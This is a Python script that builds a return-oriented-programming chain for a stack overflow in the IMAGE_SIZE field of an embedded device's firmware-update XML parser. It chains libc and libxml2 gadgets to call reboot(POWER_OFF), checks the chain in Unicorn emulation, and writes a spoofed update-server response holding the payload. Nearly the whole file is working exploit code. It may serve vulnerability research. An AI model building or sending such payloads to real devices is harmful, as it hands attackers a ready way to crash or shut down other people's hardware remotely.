#!/usr/bin/env python3
"""Build + validate the A-build (bdpprog 21MB) ROP chain: reboot(POWER_OFF).

Geometry (verified by disassembly 2026-12-06):
  netupt parser: IMAGE_SIZE copied to r7+0x10 (0x86c638)
  epilogue 0x86c78e: mov sp,r7 ; add sp,#0x2c ; pop {r4,r7,pc}
  => payload offset 36 = saved PC, stack after epilogue = payload offset 40.

Chain:
  pop5 -> mov r0,r5 (r0=scratch) -> libxml2 adder (r3=r4+r3) ->
  mov r0,r3 -> reboot(r0=POWER_OFF)
  POWER_OFF 0x4321fedc = 0x2062205e + 0x22bfde7e (both valid XML UTF-8 words)
"""
import struct, sys, os

BASE   = 0x408fe000
POP5   = BASE + 0x1f448      # 0x4091d448 pop {r3,r4,r5,r6,r7,pc}
MOVR0  = BASE + 0x2dce0      # 0x4092bce0 mov r0,r5 ; pop {r3,r4,r5,r6,r7,pc}
MOVR03 = BASE + 0x2cbe8      # 0x4092abe8 mov r0,r3 ; pop {r3,r4,r5,r6,r7,r8,sl,pc}
REBOOT = BASE + 0xbf570      # 0x409bd570 reboot(cmd)
SCRATCH= 0x40a2c230          # anon rwxp between libc and libm (A process)
ADDER  = 0x404aa0cc          # libxml2: add r3,r4,r3 ; add r4,r4,r2 ; str r5,[r0] ; stmib r0,{r3,r4} ; pop {r4,r5,r6,pc}
A_VAL  = 0x2062205e          # "^ b "
B_VAL  = 0x22bfde7e          # '~' U+07BF '"'
POWER_OFF = (A_VAL + B_VAL) & 0xffffffff
FILL = 0x41414141
OFFSET = 36

assert POWER_OFF == 0x4321FEDC

words = []
words += [POP5]
words += [FILL, FILL, SCRATCH, FILL, FILL, MOVR0]      # pop5 frame -> mov r0,r5
words += [B_VAL, A_VAL, FILL, FILL, FILL, ADDER]       # mov r0 frame -> adder
words += [FILL, FILL, FILL, MOVR03]                    # adder pop {r4,r5,r6,pc}
words += [FILL]*7 + [REBOOT]                           # mov r0,r3 frame -> reboot

payload = b'A'*OFFSET + b''.join(struct.pack('<I', w) for w in words)
assert len(words) == 25, len(words)
assert len(payload) == 136

def utf8_text(b):
    s = b.decode('utf-8')
    for ch in s:
        o = ord(ch)
        assert not (o < 0x20 and o not in (9,10,13)), hex(o)
        assert not (0x80 <= o <= 0x9f), hex(o)
        assert o not in (0xfffe,0xffff)
    return s

def report():
    print('payload bytes', len(payload))
    print('utf8 ok:', repr(utf8_text(payload)))
    for name,w in [('POP5',POP5),('MOVR0',MOVR0),('MOVR03',MOVR03),('REBOOT',REBOOT),
                   ('SCRATCH',SCRATCH),('ADDER',ADDER),('A_VAL',A_VAL),('B_VAL',B_VAL)]:
        print(f'  {name:8s} {w:08x} -> {w.to_bytes(4,"little").hex()}')

def unicorn():
    from unicorn import Uc, UC_ARCH_ARM, UC_MODE_ARM, UcError, UC_HOOK_CODE
    from unicorn.arm_const import (UC_ARM_REG_R0, UC_ARM_REG_R1, UC_ARM_REG_R2,
                                   UC_ARM_REG_R3, UC_ARM_REG_R4, UC_ARM_REG_R5,
                                   UC_ARM_REG_R6, UC_ARM_REG_R7, UC_ARM_REG_SP,
                                   UC_ARM_REG_PC)
    from elftools.elf.elffile import ELFFile
    LIBC=os.environ.get('LIBC','./libc-2.12.2.so')
    XML2=os.environ.get('XML2','./extraido-A/usr/lib/libxml2.so.2.7.6')
    uc = Uc(UC_ARCH_ARM, UC_MODE_ARM)
    uc.mem_map(0x40000000, 0x1400000)
    for path, base in ((LIBC, BASE), (XML2, 0x4045d000)):
        with open(path,'rb') as f:
            elf = ELFFile(f)
            for seg in elf.iter_segments():
                if seg['p_type']=='PT_LOAD':
                    uc.mem_write(base+seg['p_vaddr'], seg.data())
    uc.mem_write(SCRATCH, b'\x00'*0x100)
    STACK = 0xbe000000
    uc.mem_map(STACK, 0x20000)
    BUF = STACK + 0x8000
    r7frame = BUF - 0x10
    uc.mem_write(BUF, payload)
    for r in range(13):
        uc.reg_write(r, 0)
    uc.reg_write(UC_ARM_REG_R7, r7frame)
    uc.reg_write(UC_ARM_REG_SP, r7frame + 0x2c)
    r4 = int.from_bytes(uc.mem_read(r7frame+0x2c,4),'little')
    r7 = int.from_bytes(uc.mem_read(r7frame+0x30,4),'little')
    pc = int.from_bytes(uc.mem_read(r7frame+0x34,4),'little')
    print('after epilogue: r4=%08x r7=%08x pc=%08x sp=%08x' % (r4,r7,pc,r7frame+0x38))
    assert pc == POP5
    uc.reg_write(UC_ARM_REG_R4, r4)
    uc.reg_write(UC_ARM_REG_R7, r7)
    uc.reg_write(UC_ARM_REG_SP, r7frame + 0x38)
    uc.reg_write(UC_ARM_REG_PC, pc)
    SVC = REBOOT + (0xbf584 - 0xbf570)
    hits=[]
    def hook(uc, addr, size, user):
        if addr == SVC:
            regs=(uc.reg_read(UC_ARM_REG_R0), uc.reg_read(UC_ARM_REG_R1),
                  uc.reg_read(UC_ARM_REG_R2), uc.reg_read(UC_ARM_REG_R7),
                  uc.reg_read(UC_ARM_REG_PC))
            hits.append(regs)
            print('HIT SVC r0=%08x r1=%08x r2=%08x r7=%d pc=%08x' % regs)
            uc.emu_stop()
    uc.hook_add(UC_HOOK_CODE, hook)
    try:
        uc.emu_start(pc, 0, count=5000)
    except UcError as e:
        print('ERR', e, 'pc=%08x r3=%08x' % (uc.reg_read(UC_ARM_REG_PC), uc.reg_read(UC_ARM_REG_R3)))
    assert hits, 'svc not reached'
    r0,r1,r2,r7v,_ = hits[-1]
    assert r0 == 0xfee1dead and r1 == 0x28121969 and r2 == 0x4321fedc and r7v == 88
    print('UNICORN OK: reboot(POWER_OFF) syscall args correct')

def write_response(path=None):
    import base64
    assert not any(c in payload for c in b'&<>'), 'raw XML special chars in payload'
    text = payload.decode('utf-8')
    REQ_ID='00000000031542094285'
    xml = ('<?xml version="1.0" encoding="utf-8"?>'
           '<RESPONSE>'
           f'<REQ_ID>{REQ_ID}</REQ_ID>'
           '<RESULT_CD>900</RESULT_CD><MSG>u</MSG>'
           '<IMAGE_URL>http://192.0.2.10:18081/fw.ROM</IMAGE_URL>'
           '<UPDATE_CNT>1</UPDATE_CNT>'
           f'<IMAGE_SIZE>{text}</IMAGE_SIZE>'
           '<IMAGE_DIR>x</IMAGE_DIR><IMAGE_NAME>x</IMAGE_NAME>'
           '<IMAGE_REV>1</IMAGE_REV><IMAGE_VER>1</IMAGE_VER>'
           '<CDN_URL>http://192.0.2.10:18081/</CDN_URL>'
           '</RESPONSE>').encode('utf-8')
    if path is None:
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)),'rop_stack_response.xml')
    open(path,'wb').write(xml)
    open(path+'.b64','wb').write(base64.b64encode(xml))
    print('written', path, len(xml), 'raw')
    return path

if __name__ == '__main__':
    report()
    if '--unicorn' in sys.argv:
        unicorn()
    if '--write' in sys.argv:
        write_response()
